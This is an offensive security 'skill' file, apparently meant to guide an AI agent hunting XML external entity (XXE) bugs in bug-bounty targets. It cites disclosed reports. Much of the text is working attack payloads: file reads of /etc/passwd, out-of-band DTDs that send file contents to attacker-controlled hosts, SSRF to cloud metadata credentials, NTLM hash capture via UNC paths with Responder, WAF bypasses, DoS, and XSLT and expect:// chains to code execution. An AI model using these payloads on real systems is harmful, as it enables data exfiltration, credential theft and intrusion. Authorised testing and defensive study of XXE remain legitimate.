---
name: hunt-xxe
description: Hunting skill for XXE vulnerabilities. Built from 12 disclosed reports/CVEs including SVG-upload XXE, Office-doc (PPTX/DOCX) and audio (.wav/getID3) upload XXE, SOAP/SXMP XXE, RSS/feed and crawler-sitemap XXE, blind OOB XXE via parameter-entity DTD callback, local-DTD error-based exfil, NTLM-hash theft via UNC-path XXE, XXE-to-LFI, XXE-to-SSRF, and XXE-to-RCE chains (Adobe Commerce CosmicSting CVE-2024-34102, PeopleSoft CVE-2017-3548). Also a parser-ecosystem vulnerability matrix for fingerprinting hardened vs vulnerable stacks. SAML assertion-layer XXE (XSW/signature-wrapping context) is owned by hunt-saml; this skill owns generic XML-parser entity injection. Use when hunting XXE on any target — emphasis on OOB-Or-It-Didn't-Happen Gate for blind cases.
sources: github, hackerone_public, assetnote_research, splunk_security
report_count: 12
---

## Crown Jewel Targets

XXE is a critical-severity vulnerability that consistently pays at the top of bug bounty scales ($5,000–$30,000+) due to its direct path to sensitive data exfiltration and SSRF. Highest-value targets:

- **Large enterprise platforms** with XML-heavy backend integrations (finance, logistics, ride-sharing APIs)
- **Domains with file-read capability** — `/etc/passwd`, `/etc/shadow`, internal config files, AWS metadata endpoints
- **Subdomains sharing backend infrastructure** — one XXE endpoint can pivot to internal services across dozens of domains (as demonstrated by 26+ Uber domains via a single entry point)
- **API gateways** accepting XML content types — especially REST APIs that silently accept `Content-Type: application/xml`
- **File upload features** — SVG, DOCX, XLSX, PDF, PPTX parsers on the server side
- **SAML/SSO endpoints** — SAML assertions are XML-based and frequently vulnerable
- **Office/document processing services** — any feature that converts or processes user-supplied documents

---

## Attack Surface Signals

### URL Patterns
```
/api/v*/xml
/upload
/import
/parse
/convert
/saml/acs
/sso/saml
/feed
/rss
/sitemap
/webdav
/soap/*
/wsdl
/service.asmx
/xmlrpc
/graphql (multipart with XML)
```

### Request/Response Headers
```
Content-Type: application/xml
Content-Type: text/xml
Content-Type: application/soap+xml
Content-Type: multipart/form-data  ← check file upload fields
Accept: application/xml
X-Content-Type-Options: (absent — good sign of loose parsing)
```

### JavaScript Patterns (source recon)
```javascript
// Look for in JS bundles
XMLSerializer
DOMParser
parseFromString
new ActiveXObject("Microsoft.XMLDOM")
$.parseXML(
xml2js
libxmljs
lxml
```

### Tech Stack Signals
- **Java stacks**: Spring, Struts, JAX-WS — default XML parsers (SAX, DOM) are XXE-vulnerable without explicit hardening
- **PHP**: `simplexml_load_string()`, `DOMDocument::loadXML()` — vulnerable by default pre-PHP 8
- **Python**: `lxml`, `xml.etree` (safe by default), `xml.sax` (unsafe)
- **Ruby**: `Nokogiri` older versions, `REXML`
- **Node.js**: `xml2js`, `libxmljs`, `fast-xml-parser` (older versions)
- **WSDL/SOAP services**: Always test — legacy XML parsing virtually guaranteed
- **File parsers**: Apache POI (Java), python-docx, LibreOffice integrations

---

## Step-by-Step Hunting Methodology

1. **Map every XML entry point** — Use Burp Suite passive scanner to flag all requests/responses with XML content types. Also intercept JSON endpoints and manually swap `Content-Type` to `application/xml` with equivalent XML body.

2. **Identify file upload features** — Upload SVG, DOCX, XLSX, and observe if the server processes/renders content. These are often XML under the hood.

3. **Attempt inline XXE (classic file read)** — Replace the XML body with a basic entity test payload targeting `/etc/passwd` or `C:\Windows\win.ini`. Observe if the value is reflected in the response.

4. **If no reflection, pivot to Blind OOB** — Set up an OOB listener (Burp Collaborator, interactsh, or a self-hosted netcat server). Inject an external entity pointing to your callback URL. Confirm DNS/HTTP hit to validate the parser is making outbound connections.

5. **Escalate Blind OOB to file exfiltration** — Use a two-stage payload: first entity loads local file, second entity sends it OOB via HTTP parameter or DNS exfiltration.

6. **Test SSRF pivot** — Point the external entity at internal network addresses (`http://169.254.169.254/latest/meta-data/`, `http://10.0.0.1/`, `http://localhost:8080/admin`). Look for differences in response timing or error messages.

7. **Test all subdomains sharing the same backend** — If one subdomain is vulnerable, enumerate and test all others systematically. Shared backend infrastructure means shared vulnerability.

8. **Test parameter-level injection** — Some endpoints parse only specific XML nodes. Inject entities into every element value, attribute value, and even element names.

9. **Test for error-based exfiltration** — If OOB is blocked, trigger XML parsing errors that include file content in the error message returned to the client.

10. **Document the full impact chain** — Demonstrate: file read → SSRF → internal service access → note which internal domains/IPs are reachable.

---

## Payload & Detection Patterns

### Error-based exfil via local-DTD repurposing (zero network egress)
When both `file://` outbound AND external-DTD fetch are blocked, reference a DTD already on disk and redefine one of its internal entities so the target file content leaks in the parse error:
```xml
<!DOCTYPE foo [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; err SYSTEM &#x27;file:///nonexist/%file;&#x27;>">
    %eval; %err;'>
  %local_dtd; ]>
```
Needs zero network egress. Local DTD paths differ per distro (yelp/docbookx is common) — enumerate. (PortSwigger: XXE by repurposing a local DTD.)

### Classic In-Band File Read
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>
```

### Windows Equivalent
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
]>
<root><data>&xxe;</data></root>
```

### Blind OOB — DNS/HTTP Callback
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://YOUR.BURPCOLLABORATOR.net/xxe-test">
]>
<root><data>&xxe;</data></root>
```

### Blind OOB — File Exfiltration via Parameter Entity (two-stage)
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd SYSTEM "http://YOUR-SERVER/evil.dtd">
  %dtd;
]>
<root><data>trigger</data></root>
```

**evil.dtd (hosted on attacker server):**
```xml
<!ENTITY % all "<!ENTITY send SYSTEM 'http://YOUR-SERVER/?data=%file;'>">
%all;
```

### SSRF via XXE (AWS Metadata)
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY ssrf SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<root><data>&ssrf;</data></root>
```

### SVG XXE (for file upload endpoints)
```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<svg width="512px" height="512px" xmlns="http://www.w3.org/2000/svg">
  <text font-size="14" x="0" y="16">&xxe;</text>
</svg>
```

### DOCX/XLSX XXE — Inject into `[Content_Types].xml` or `word/document.xml`
```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<Types xmlns="..."><Default Extension="rels" ContentType="&xxe;"/></Types>
```

### Content-Type Swap (JSON to XML)
```bash
# Original JSON request
curl -X POST https://target.com/api/endpoint \
  -H "Content-Type: application/json" \
  -d '{"user":"test"}'

# Converted to XML for XXE testing
curl -X POST https://target.com/api/endpoint \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://COLLABORATOR.net">]><user>&xxe;</user>'
```

### Grep Patterns for Source Code Review
```bash
# PHP
grep -rn "simplexml_load_string\|DOMDocument\|xml_parse\|loadXML\|SimpleXMLElement" .

# Java
grep -rn "DocumentBuilder\|SAXParser\|XMLReader\|XMLInputFactory\|TransformerFactory" .

# Python
grep -rn "lxml\|xml.sax\|parseString\|fromstring\|etree.parse" .

# Look for missing hardening
grep -rn "FEATURE_EXTERNAL_GENERAL_ENTITIES\|setExpandEntityReferences\|setFeature.*false" .
```

---

## Common Root Causes

1. **Default parser configurations** — Java's `DocumentBuilderFactory`, PHP's `DOMDocument`, and Python's `lxml` all support external entities by default. Developers use them without reading the security docs.

2. **Framework upgrades without security re-review** — Older versions of Spring, Struts, and similar frameworks enabled XXE by default; developers didn't re-audit XML handling when libraries changed.

3. **Hidden XML consumption** — Developers accept JSON at the API layer but convert to XML internally, or use libraries (Apache POI, python-docx) to process uploads without realizing those formats are XML containers.

4. **Copy-paste code from StackOverflow** — XML parsing examples online rarely include entity disabling. Developers copy minimal working examples straight into production.

5. **SAML/SSO library misconfigurations** — SSO integrations often delegate XML parsing to third-party libraries with XXE enabled; developers assume "library handles security."

6. **Testing gaps on non-primary content types** — QA tests JSON APIs extensively; XML code paths receive minimal security testing because they're secondary or legacy.

7. **Microservice XML messaging** — Internal service-to-service communication uses XML (SOAP, custom schemas) and is treated as a "trusted internal" concern, bypassing security review.

---

## Bypass Techniques

### Defense: Keyword blacklist (`ENTITY`, `DOCTYPE`, `SYSTEM`)
```xml
<!-- Case variation -->
<!DoCtYpE foo [<!EnTiTy xxe SyStEm "file:///etc/passwd">]>

<!-- Encoding bypass -->
<?xml version="1.0" encoding="UTF-16"?>
(submit the entire payload UTF-16 encoded)

<!-- Parameter entity instead of general entity -->
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com"> %xxe;]>
```

### Defense: External entity fetching disabled (file:// blocked)
```xml
<!-- Try alternative URI schemes -->
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY xxe SYSTEM "netdoc:///etc/passwd">       <!-- Java -->
<!ENTITY xxe SYSTEM "jar:file:///etc/passwd!/">   <!-- Java -->
<!ENTITY xxe SYSTEM "gopher://internal-service:80/_GET%20/">
```

### Defense: WAF blocking XXE patterns
```xml
<!-- Chunked transfer encoding to bypass WAF inspection -->
Transfer-Encoding: chunked

<!-- HTTP request splitting with XML payload spread across chunks -->

<!-- Use XML comments to break signatures -->
<!-–- -->DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>

<!-- Nested encoding -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "&#x66;&#x69;&#x6c;&#x65;:///etc/passwd">]>
```

### Defense: Network egress filtering (OOB blocked)
```xml
<!-- DNS-only exfiltration (port 53 often allowed) -->
<!ENTITY % data SYSTEM "file:///etc/hostname">
<!ENTITY % send "<!ENTITY exfil SYSTEM 'http://%data;.attacker.com/'>">

<!-- Error-based exfiltration (no outbound needed) -->
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY % error SYSTEM 'file:///notexist/%file;'>">
  %eval; %error;
]>
```

### Defense: Content-Type validation
```
# Try mismatched Content-Type headers
Content-Type: application/json; charset=xml
Content-Type: application/xml+json
# Or simply omit Content-Type and let the server sniff
```

### Defense: Input length limits
```xml
<!-- Use billion laughs to test parser limits, and use short file paths -->
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;">
]>
<!-- Escalate to demonstrate DoS if XXE file-read is patched -->
```

---

## Parser-ecosystem vulnerability matrix

XXE classic payloads (`<!ENTITY xxe SYSTEM "file://...">`) are not universally exploitable in 2026. Most mainstream language ecosystems have hardened their default XML parsers since 2018-2024. Fingerprint the target stack BEFORE investing time in XXE — sometimes the parser is already safe and the bug class doesn't apply.

| Ecosystem / parser | Default behavior on SYSTEM entity | Vulnerable by default? |
|---|---|---|
| Java SAX / DOM (`XMLInputFactory` without disabling external entities) | Expands SYSTEM file:// | **YES** |
| Java JAXB / JAX-WS (older Spring versions) | Expands | **YES** |
| PHP `DOMDocument` with `LIBXML_NOENT` flag | Expands SYSTEM | **YES** |
| PHP `simplexml_load_*` with `LIBXML_NOENT` | Expands | **YES** |
| .NET `XmlDocument` with `XmlResolver` explicitly set | Expands | **YES** |
| .NET `XmlReader` with `DtdProcessing=Parse` + `XmlResolver` explicitly set | Expands | **YES** (default since .NET 4.5.2 is `DtdProcessing.Prohibit`, which THROWS on any DOCTYPE — modern default is safe) |
| Python `xml.etree.ElementTree` ≥ 3.7.1 | SYSTEM disabled | NO |
| Python `lxml` (verified 6.x; likely ≥ 5.x) | Drops SYSTEM file content even with `resolve_entities=True`; may still issue network fetches when `no_network=False` | NO for file read (verified locally on 6.1.0 — see `docs/verification/phase2g-saml-mfa-xxe.md`) |
| Python `xml.dom.minidom` | Default safe in current versions | NO |
| Python `defusedxml.lxml` | Disabled | NO |
| Ruby Nokogiri default | Disabled | NO |
| Ruby Nokogiri with `Nokogiri::XML::ParseOptions::DTDLOAD` | Expands | **YES** |
| Apache Struts (older) | Often expands | **YES** |
| Embedded IoT / industrial XML processors (firmware) | Frequently vulnerable | **YES** |
| Microsoft Office OOXML processors that re-parse user content | Vulnerable in some legacy paths | **YES** |

**Fingerprint signals to look for:**

- `Server: Apache Tomcat`, `X-Powered-By: Servlet` → Java backend → **likely YES**
- `X-Powered-By: PHP/...` + endpoint that ingests XML → **likely YES** if app uses `DOMDocument`
- `Server: Microsoft-IIS` with `.aspx` and XML SOAP → **likely YES** on legacy code
- Server says nothing identifiable + endpoint accepts XML → **probe with `&hello;` first**; if the inline entity expands, escalate to SYSTEM. If the inline entity also fails to expand, the parser may be hardened — pivot.

**Pre-Severity Gate:** before claiming XXE on a candidate endpoint, run the inline-entity probe (`<!ENTITY hello "world!">` then `&hello;` in a node). If `hello!` does NOT echo back, parser-level entity expansion is disabled and SYSTEM file:// won't work either. Don't waste cycles on a hardened parser.

---

## Gate 0 Validation

Before writing the report, answer all three:

1. **What can the attacker DO right now?**
   - Can you show the contents of `/etc/passwd` or `win.ini` in the response? OR can you demonstrate a confirmed OOB callback with a file's contents transmitted to your server? OR can you reach an internal SSRF endpoint (metadata, internal admin)?

2. **What does the victim LOSE?**
   - Specific sensitive data must be identified: internal credentials, AWS IAM keys, application config files with DB passwords, PII, or internal network topology. "Parser made a DNS request" alone is insufficient — escalate to demonstrate actual data exposure or internal access.

3. **Can it be reproduced in 10 minutes from scratch?**
   - You must have a single `curl` command or Burp repeater request that a triage engineer can run against the live target and see the impact within 10 minutes, with zero ambiguity about the vulnerable parameter and endpoint.

---

## Real Impact — high-yield target shapes

- **Single endpoint → shared-microservice fan-out (Uber-scale)** — one vulnerable XML parser behind a shared internal microservice was reachable through 26+ public domains; blind OOB → `/etc/passwd` + internal config + AWS IMDS creds reusable across the fleet. When one subdomain is vulnerable, enumerate every sibling that hits the same backend.
- **Document/upload → local file read** — SVG/Office upload to a doc-processing feature; parser resolves the embedded DTD and returns config files (DB connection strings, API keys) in output or error. No auth bypass beyond a standard account.
- **JSON API → hidden XML parser → SSRF** — a REST endpoint that also parses `application/xml`; unpatched Java `DocumentBuilderFactory` + SYSTEM entity at `http://10.0.0.x`/IMDS → internal admin + temporary IAM creds from one authenticated call.

---

## Disclosed Report Citations (2016-2024)

Real, verified bug-bounty / coordinated-disclosure cases. Three (#3, #5, #6) are OOB-required (blind) — they cross-reference the `hunt-ssrf` OOB-Or-It-Didn't-Happen Gate and cannot be claimed without a Collaborator/interactsh callback.

1. **Mail.ru — Pulse RSS/Atom feed XXE (file read)** ([H1 #505947](https://hackerone.com/reports/505947))
    - Subclass: direct file-read XXE (in-band)
    - Payload: `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` inside RSS feed body → `<title>&xxe;</title>` reflected in response
    - Root cause: pulse.mail.ru RSS/Atom ingestion called an XML parser with `external general entities` enabled
    - Year: 2019 — **$6,000**

2. **Twitter — sms-be-vip.twitter.com SOAP/SXMP servlet XXE** ([H1 #248668](https://hackerone.com/reports/248668))
    - Subclass: SOAP XXE (cloudhopper SXMP servlet) — confirmed via HTTP callback **and** reflected file read
    - Payload: `<!DOCTYPE r [<!ENTITY % ext SYSTEM "http://attacker/x.dtd"> %ext;]>` chained in SXMP request body
    - Root cause: Cloudhopper SXMP servlet parsed inbound XML with default JAXP settings (entities resolved)
    - Year: 2017 — **$10,080** (classic SOAP-XXE reference case)

3. **Zivver — SVG profile-picture upload XXE → SSRF** ([H1 #897244](https://hackerone.com/reports/897244))
    - Subclass: SVG-upload XXE, OOB-confirmed, chains to SSRF
    - Payload: SVG with `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><text>&xxe;</text>`
    - Root cause: server thumbnailed uploaded SVG with an XML parser that resolved external entities; no entity-resolver shutdown
    - Year: 2020 — Zivver had no paid program at the time

4. **Open-Xchange — Blind XXE via PowerPoint (.pptx) import** ([H1 #334488](https://hackerone.com/reports/334488))
    - Subclass: Office-doc XXE (PPTX = ZIP of XML parts), OOB-required
    - Payload: modify `ppt/slides/slide1.xml` inside the .pptx ZIP to include `<!DOCTYPE x [<!ENTITY % a SYSTEM "http://attacker/d.dtd"> %a;]>`; external DTD chains parameter entities to exfil `file:///etc/passwd` over HTTP
    - Root cause: PowerPoint parser pre-rendered the XML parts of the OOXML container before disabling entity resolution
    - Year: 2018 — **$2,000**

5. **Uber — Blind OOB XXE on ubermovement.com** ([H1 #154096](https://hackerone.com/reports/154096))
    - Subclass: blind OOB XXE (third-party vendor product), OOB-required
    - Payload: `<!DOCTYPE r [<!ENTITY ping SYSTEM "http://attacker.example/">]><search><q>&ping;</q></search>`
    - Root cause: generic XML endpoint in Movement's vendor stack accepted XML and resolved system entities; no data exfil possible (sandboxed), only blind ping
    - Year: 2016 — **$500**

6. **Adobe Commerce / Magento — "CosmicSting" CVE-2024-34102** ([Assetnote writeup](https://www.assetnote.io/resources/research/why-nested-deserialization-is-harmful-magento-xxe-cve-2024-34102))
    - Subclass: XXE-to-RCE (nested deserialization → XXE in Laminas request body) — modern, exploited in the wild
    - Payload: REST API JSON request whose nested `simplexml_load_string()` reaches `<!DOCTYPE r [<!ENTITY % d SYSTEM "http://attacker/x.dtd"> %d;]>`; external DTD reads `app/etc/env.php` (admin crypt-key) and POSTs it back; key forges admin token → RCE
    - Root cause: `Laminas\Http\PhpEnvironment\Request` deserialized `simplexml_load_string` on attacker-controlled body without `LIBXML_NOENT` protections
    - Year: 2024 — Adobe HackerOne bounty paid, CVSS 9.8

---

## Techniques From Disclosed Paid Reports (HackerOne)

Concrete methods harvested from disclosed/paid reports that the sections above did not already cover. Each is a distinct delivery or escalation primitive — not a rename of an existing one.

### NTLM hash theft via UNC-path XXE (Windows backends)
On Windows, a SYSTEM entity pointing at a UNC/SMB path forces the parser to authenticate to your SMB server, leaking the service account's **Net-NTLMv2** hash — even when the result is never reflected (blind). No `file://` read of local disk required; the win is the SMB handshake itself.
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "\\attacker-vps\share\x">
]>
<root><data>&xxe;</data></root>
```
Alt form: `<!ENTITY xxe SYSTEM "file://attacker-vps/share/x">` or parameter-entity `<!ENTITY % p SYSTEM "//attacker-vps/s"> %p;`.
- **Delivery**: SpellCheck / any XML-accepting endpoint on an IIS/.NET or Java-on-Windows host.
- **Detection**: run `responder -I eth0` or `impacket-smbserver share ./ -smb2support` on your VPS; a captured `NTLMv2-SSP Hash` confirms. Crack offline with hashcat `-m 5600` or relay it. Same endpoint (full-read XXE) also reached internal HTTP (SSRF) and caused DoS.
- Report: https://hackerone.com/reports/715949

### Audio / media file-upload XXE (WordPress Media Library, PHP 8 + LIBXML_NOENT)
XML parsing hides inside **audio metadata** extraction, not just SVG/Office. The WordPress core Media Library (getID3 path) parsed embedded XML from an uploaded `.wav`; on PHP 8 the libxml default flipped so `LIBXML_NOENT` re-enabled entity substitution, making a previously-dormant path live.
- **Delivery**: upload a crafted `.wav` (embed a malicious `<?xml ... <!DOCTYPE ...>` chunk) to the Media Library as any authenticated user. Blind — pair with the parameter-entity external-DTD OOB exfil pattern already in this skill (`%dtd;` → `file:///etc/passwd` over HTTP).
- **Why it matters**: broadens the file-upload surface to audio (`.wav`), and flags the PHP-8 `LIBXML_NOENT` regression — re-test "safe" PHP apps after a PHP 8 upgrade. Chains to SSRF and to Phar-deserialization RCE.
- **Detection**: self-hosted DTD callback hit = confirmed; escalate to file content in the follow-up `?data=` request.
- Report: https://hackerone.com/reports/1095645

### Web-crawler / sitemap XXE and the single-line-read limitation
XML parsed by a server-side **web crawler ingesting an attacker-controlled sitemap/feed** is a reachable sink even with no upload or direct POST. Point the crawler at your URL serving a malicious sitemap XML. Note the real-world constraint: some reflections return only **one line** of the target file — pick single-line, high-value targets (`/etc/hostname`, the first line of a token/key file, `file:///proc/self/environ` fragments) rather than multi-line `/etc/passwd`.
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">
  <url><loc>&xxe;</loc></url>
</urlset>
```
- **Delivery**: submit your URL to any "add site / crawl / import feed / verify sitemap" feature; host the payload at `/sitemap.xml`.
- Report: https://hackerone.com/reports/1156748

### External DTD hosted on a trusted bucket (S3) — egress/allow-list bypass
When the parser fetches external DTDs but outbound is restricted to trusted hosts (or a WAF flags raw attacker domains), host `evil.dtd` on an **S3 bucket** (or any CDN/cloud-storage origin) and reference it. The HTTPS, reputable-domain fetch sails past naive allow-lists and TLS-only egress rules while still driving the parameter-entity exfil chain.
```xml
<!DOCTYPE r [ <!ENTITY % d SYSTEM "https://attacker-bucket.s3.amazonaws.com/evil.dtd"> %d; ]>
```
- Report: https://hackerone.com/reports/1217114

### XXE → RCE on Oracle PeopleSoft (CVE-2017-3548)
Concrete disclosed instance of the XXE→RCE escalation this skill references conceptually: XXE in an unpatched Oracle PeopleSoft instance was leveraged to **create a new OS service** on the server, i.e. full remote code execution rather than mere file read.
- **Delivery**: PeopleSoft XML endpoints; fingerprint version and map to the CVE-2017-3548 patch level before testing.
- **Takeaway**: on enterprise Java middleware (PeopleSoft/WebLogic/SOAP), always attempt the RCE escalation (XSLT extension / deserialization gadget) after confirming entity expansion — the ceiling is RCE, not disclosure.
- Report: https://hackerone.com/reports/710654

### WordPress XML-RPC surface: pingback SSRF/DoS + RSS username enumeration
Adjacent XML attack surface on WordPress that routinely pays as supporting impact. `xmlrpc.php` `pingback.ping` makes the server issue outbound requests to an attacker-chosen URL (SSRF primitive and request-amplification DoS), and `system.multicall` enables high-rate credential brute force; the RSS/feed generator leaks valid **usernames**.
```xml
<?xml version="1.0"?>
<methodCall>
  <methodName>pingback.ping</methodName>
  <params>
    <param><value><string>http://attacker-collab/</string></value></param>
    <param><value><string>https://target/?p=1</string></value></param>
  </params>
</methodCall>
```
- **Detection**: POST to `/xmlrpc.php`; a Collaborator hit from `pingback.ping` confirms SSRF. `/?feed=rss2&author=1..N` or the comment RSS enumerates authors.
- Report: https://hackerone.com/reports/2299069

---

## Related Skills & Chains

- **`hunt-ssrf`** — XXE is SSRF-with-XML-syntax once you discover the parser fetches external entities. Chain primitive: blind XXE OOB `<!ENTITY % x SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/role">` → exfil AWS IMDS creds via parameter-entity DTD callback → STS AssumeRole chain. Where pure SSRF is filter-blocked, `gopher://` via XXE-in-`libxml2` can still reach Redis/SMTP.
- **`hunt-file-upload`** — XXE most often hides inside file-upload features that quietly parse XML (DOCX/XLSX/PPTX, SVG, GPX, KML, OOXML, SOAP attachments). Chain primitive: upload DOCX with malicious `[Content_Types].xml` containing parameter-entity DTD → OOB file read of `/etc/passwd` / `web.config` / `.aws/credentials` via the document parser running server-side.
- **`hunt-rce`** — XXE → RCE is rare but real on PHP (`expect://`), Java (XSLT extensions with `<xsl:script>`/Xalan), and older XmlSpy/SAXON deployments. Chain primitive: XXE in a Java endpoint using a vulnerable XSLT processor → `<xsl:value-of select="rt:exec(rt:getRuntime(),'id')"/>` → RCE; or PHP XXE with `expect://id` stream wrapper enabled → direct RCE.
- **`hunt-sharepoint`** — On-prem SharePoint/Exchange/IIS stacks have a long history of XXE in SOAP/CSOM/EWS endpoints. Chain primitive: anonymous XXE in `_vti_bin/*.asmx` or EWS SOAP → read `web.config` → recover `<machineKey>` → ViewState deserialization → RCE (the ToolShell-adjacent precondition).
- **`security-arsenal`** — Reach for the XXE payload tree: standard SYSTEM file read, parameter-entity OOB DTD pattern (the `%` indirection that makes blind XXE work), `php://filter/convert.base64-encode/resource=` for binary-safe read, XInclude (`<xi:include href=...>`) when DOCTYPE is blocked, billion-laughs/quadratic-blowup for DoS, and the `jar://` / `netdoc://` Java-specific wrappers.
- **`triage-validation`** — Apply the Reproducibility + Pre-Severity Gates. An XXE that only triggers an OOB DNS callback with NO data exfil is Low/Medium (information disclosure of "this parser fetches entities"), not Critical. Critical needs proof of file read or internal HTTP — show the actual `/etc/passwd` content or the IMDS JSON response in the report.

---

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques and recent research. Fetch the URL when a technique looks directly applicable to a target.

### Exploiting XXE with local DTD files (2018, top-10 #7)
- **What:** Use locally-available DTD files on the target server to perform parameter-entity XXE when external DTD loading is blocked
- **When to use:** target blocks outbound connections (no OOB DTD fetch) but the XML parser processes DOCTYPE declarations
- **Key insight:** enumerate local DTD files (`/usr/share/xml/fontconfig/fonts.dtd`, `/usr/share/yelp/dtd/docbookx.dtd`, etc.) and redefine their parameter entities to inject XXE payloads — works even with firewall-blocked outbound connections
- URL: https://mohemiv.com/all/exploiting-xxe-with-local-dtd-files/

### Impossible XXE in PHP (2025)
- **What:** XXE exploitation in PHP contexts previously thought impossible due to `libxml2` entity restrictions
- **When to use:** PHP targets using `libxml2` where standard XXE payloads fail
- **Key insight:** specific PHP XML parsing functions and configurations can still be exploited despite `LIBXML_NONET` and `libxml_disable_entity_loader()` — tests specific to PHP's stream wrappers
- URL: https://swarm.ptsecurity.com/impossible-xxe-in-php/

### Nested deserialization → XXE: Magento CVE-2024-34102 (2024)
- **What:** Chain nested deserialization to reach an XXE-vulnerable XML parser that isn't directly exposed
- **When to use:** target uses Magento/Adobe Commerce, or any app where XML parsing is triggered indirectly through deserialization
- **Key insight:** the XML parser isn't on a direct endpoint — it's reached through a deserialization chain that processes serialized data containing XML, bypassing any input-layer XXE protections. Pre-auth critical RCE on Magento.
- URL: https://www.assetnote.io/resources/research/why-nested-deserialization-is-harmful-magento-xxe-cve-2024-34102

### XXE in file upload functionality (2015, top-10 #7)
- **What:** XXE via file uploads — DOCX, XLSX, SVG, GPX, KML, and other XML-based file formats
- **When to use:** any file upload feature that accepts Office documents, SVGs, or XML-based formats
- **Key insight:** inject XXE payloads into XML components within file archives (`[Content_Types].xml` in DOCX/XLSX, metadata in SVG/GPX) — the server-side parser processes the XML when converting, thumbnailing, or extracting metadata
- URL: https://www.youtube.com/watch?v=ouBwRZJHmmo

### XXE-scape through the front door: XXE + HTTP request smuggling (2020)
- **What:** Combine XXE with HTTP request smuggling to bypass WAF/firewall XXE protections
- **When to use:** target has an XML endpoint behind a WAF that blocks XXE payloads
- **Key insight:** smuggle the XXE payload through the front-end proxy so it bypasses WAF inspection but reaches the backend XML parser — the WAF sees a clean request but the backend processes the smuggled XXE
- URL: https://honoki.net/2020/03/18/xxe-scape-through-the-front-door-circumventing-the-firewall-with-http-request-smuggling/

### Automating local DTD discovery for XXE exploitation (2019)
- **What:** Automated tooling to discover which local DTD files exist on the target for local-DTD XXE attacks
- **When to use:** after confirming XXE exists but OOB is blocked — systematically enumerate local DTDs
- **Key insight:** send entity declarations referencing known DTD paths and observe error messages — different error for "file exists but entity redefinition fails" vs "file not found" enables boolean enumeration of the filesystem
- URL: https://blog.h3xstream.com/2019/07/automating-local-dtd-discovery-for-xxe.html

### From XXE to NTLM Domain Hashes (2018)
- **What:** Use XXE SSRF to capture NTLM hashes from Windows domain-joined servers
- **When to use:** target is a Windows/.NET server on an Active Directory domain
- **Key insight:** XXE `SYSTEM "\\attacker-ip\share"` triggers an SMB connection that leaks the server's NTLM hash — capture with Responder/ntlmrelayx for offline cracking or relay attacks. Also works via `http://attacker` triggering NTLM auto-auth.
- URL: https://techblog.mediaservice.net/2018/02/from-xml-external-entity-to-ntlm-domain-hashes/

### SAML XML Injection (2021, Adam Roberts / NCC Group)
- **What:** Inject XML into SAML assertion fields to achieve XXE or XSW in SAML processors
- **When to use:** target uses SAML SSO — the SAML assertion is itself XML
- **Key insight:** SAML assertions are XML documents processed by the SP's XML parser — inject XXE or XSW payloads into NameID, AttributeValue, or other user-controlled fields to exploit the SAML assertion parser
- URL: https://www.nccgroup.com/research/saml-xml-injection/